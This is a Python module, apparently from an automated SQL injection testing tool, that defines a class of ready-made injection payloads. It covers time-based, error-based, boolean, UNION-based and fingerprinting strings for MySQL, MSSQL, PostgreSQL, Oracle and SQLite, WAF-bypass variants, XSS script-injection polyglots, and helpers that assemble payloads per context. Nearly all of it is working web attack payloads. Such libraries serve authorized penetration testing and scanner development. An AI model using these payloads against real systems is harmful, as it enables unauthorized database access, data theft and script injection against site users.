"""SQL injection polyglot payloads that work across multiple databases."""

from typing import List, Dict


class PolyglotPayloads:
    """SQL injection polyglot payloads designed to work across multiple DBMS."""

    # Time-based polyglots (work on multiple databases)
    TIME_BASED = [
        # MySQL SLEEP + MSSQL WAITFOR + PostgreSQL pg_sleep
        "SLEEP(1) /*' or SLEEP(1) or '\" or SLEEP(1) or \"*/",

        # Complex polyglot with multiple DB support
        (
            "SELECT 1,2,IF(SUBSTR(@@version,1,1)<5,BENCHMARK(2000000,SHA1(0xDE7EC71F1)),SLEEP(1))"
            "/*'XOR(IF(SUBSTR(@@version,1,1)<5,BENCHMARK(2000000,SHA1(0xDE7EC71F1)),SLEEP(1)))OR'"
            "|\"XOR(IF(SUBSTR(@@version,1,1)<5,BENCHMARK(2000000,SHA1(0xDE7EC71F1)),SLEEP(1)))OR\"*/"
        ),

        # Simplified time-based polyglot
        "1' AND SLEEP(5)-- -/*' AND pg_sleep(5)-- -*/",

        # MSSQL + MySQL time
        "';WAITFOR DELAY '0:0:5'-- -/*' AND SLEEP(5)-- -*/",
    ]

    # Error-based polyglots
    ERROR_BASED = [
        # Works on MySQL (EXTRACTVALUE) and basic error trigger on others
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,version()))-- -",

        # Quote-based error trigger
        "'\"",
        "'\"\\'\\\"",

        # Generic error polyglot
        "1' AND '1'='1",
    ]

    # Boolean-based polyglots
    BOOLEAN_BASED = [
        # Works across most databases
        "' AND 1=1-- -",
        "' AND 1=2-- -",
        " AND 1=1-- -",
        " AND 1=2-- -",

        # OR-based
        "' OR 1=1-- -",
        "' OR '1'='1'-- -",
        " OR 1=1-- -",
    ]

    # UNION-based polyglots
    UNION_BASED = [
        # NULL-based UNION (works on most)
        "' UNION SELECT NULL-- -",
        "' UNION SELECT NULL,NULL-- -",
        "' UNION SELECT NULL,NULL,NULL-- -",

        # String-based UNION
        "' UNION SELECT 'a'-- -",
        "' UNION SELECT 'a','b'-- -",

        # Number-based UNION
        "' UNION SELECT 1-- -",
        "' UNION SELECT 1,2-- -",
        "' UNION SELECT 1,2,3-- -",
    ]

    # Comment polyglots (various comment styles)
    COMMENT_POLYGLOTS = [
        "-- -",    # Standard SQL
        "--",      # Standard SQL
        "#",       # MySQL
        "/**/",    # Multi-line comment
        ";--",     # Statement terminator + comment
        ";#",      # Statement terminator + MySQL comment
        "-- \n",   # Comment with newline
    ]

    # Generic detection polyglots (for initial detection)
    DETECTION = [
        # Quote-based detection
        "'",
        '"',
        "'\"",
        "''",
        '""',

        # Number-based detection
        "1'",
        '1"',
        "1 AND 1=1",
        "1 AND 1=2",

        # Function-based detection
        "1'AND(1)=(1)-- -",
        "1'AND'1'='1",

        # Comment-based detection
        "1/**/AND/**/1=1",
        "1'/**/AND/**/1=1-- -",
    ]

    # Advanced polyglots for WAF bypass
    ADVANCED_POLYGLOTS = [
        # Multi-context polyglot
        "'-var x=1;%0d%0a-->*/</script><script>alert(1)</script>{{7*7}}",

        # XSS + SQLi polyglot
        "'\"-->]]>*/</script><script>/*<![CDATA[*/alert(1)/*]]>*/</script>'\"",

        # SQL comment polyglot
        "' UNION SELECT 1,2,3-- -/*' UNION SELECT 1,2,3-- -*/",

        # Nested comment bypass
        "'/**/UNION/**/SELECT/**/1,2,3-- -",

        # Case variation polyglot
        "'uNiOn SeLeCt 1,2,3-- -",
    ]

    # Context-aware polyglots
    CONTEXT_POLYGLOTS = {
        # For string context (inside single quotes)
        'string_single': [
            "' OR '1'='1",
            "' AND '1'='1",
            "') OR ('1'='1",
            "')) OR (('1'='1",
        ],
        # For string context (inside double quotes)
        'string_double': [
            '" OR "1"="1',
            '" AND "1"="1',
            '") OR ("1"="1',
            '")) OR (("1"="1',
        ],
        # For numeric context
        'numeric': [
            " OR 1=1",
            " AND 1=1",
            ") OR (1=1",
            ")) OR ((1=1",
            " OR 1=1-- -",
        ],
        # For ORDER BY context
        'order_by': [
            "1,1",
            "1,2",
            "(SELECT 1)",
            "IF(1=1,1,2)",
            "1 ASC,1",
        ],
        # For LIMIT context
        'limit': [
            "1,1",
            "1 OFFSET 0",
            "0,1",
        ],
    }

    # Database fingerprinting polyglots
    FINGERPRINT_POLYGLOTS = [
        # MySQL specific
        {"payload": "' AND @@version-- -", "indicator": "mysql", "dbms": "mysql"},
        {"payload": "' AND VERSION()-- -", "indicator": "mysql", "dbms": "mysql"},

        # MSSQL specific
        {"payload": "' AND @@SERVERNAME-- -", "indicator": "mssql", "dbms": "mssql"},

        # PostgreSQL specific
        {"payload": "' AND version()-- -", "indicator": "postgresql", "dbms": "postgresql"},

        # Oracle specific
        {"payload": "' AND (SELECT banner FROM v$version WHERE rownum=1)-- -", "indicator": "oracle", "dbms": "oracle"},

        # SQLite specific
        {"payload": "' AND sqlite_version()-- -", "indicator": "sqlite", "dbms": "sqlite"},
    ]

    @classmethod
    def get_all_polyglots(cls) -> List[str]:
        """Get all polyglot payloads."""
        payloads = []
        payloads.extend(cls.TIME_BASED)
        payloads.extend(cls.ERROR_BASED)
        payloads.extend(cls.BOOLEAN_BASED)
        payloads.extend(cls.UNION_BASED)
        payloads.extend(cls.DETECTION)
        payloads.extend(cls.ADVANCED_POLYGLOTS)
        return payloads

    @classmethod
    def get_detection_payloads(cls) -> List[str]:
        """Get payloads for initial SQLi detection."""
        return cls.DETECTION + cls.ERROR_BASED

    @classmethod
    def get_context_payloads(cls, context: str) -> List[str]:
        """Get payloads for a specific injection context."""
        return cls.CONTEXT_POLYGLOTS.get(context, cls.BOOLEAN_BASED)

    @classmethod
    def get_all_time_based(cls) -> List[Dict[str, any]]:
        """Get time-based polyglots with metadata."""
        return [
            {"payload": p, "delay": 5, "dbms": "multi"} for p in cls.TIME_BASED
        ]

    @classmethod
    def create_polyglot(cls, base_payload: str, contexts: List[str] = None) -> str:
        """Create a polyglot from a base payload for multiple contexts."""
        if contexts is None:
            contexts = ['string_single', 'string_double', 'numeric']

        parts = []

        if 'string_single' in contexts:
            parts.append(f"'{base_payload}'")

        if 'string_double' in contexts:
            parts.append(f'"{base_payload}"')

        if 'numeric' in contexts:
            parts.append(base_payload)

        # Combine with OR
        return ' OR '.join(parts) + '-- -'
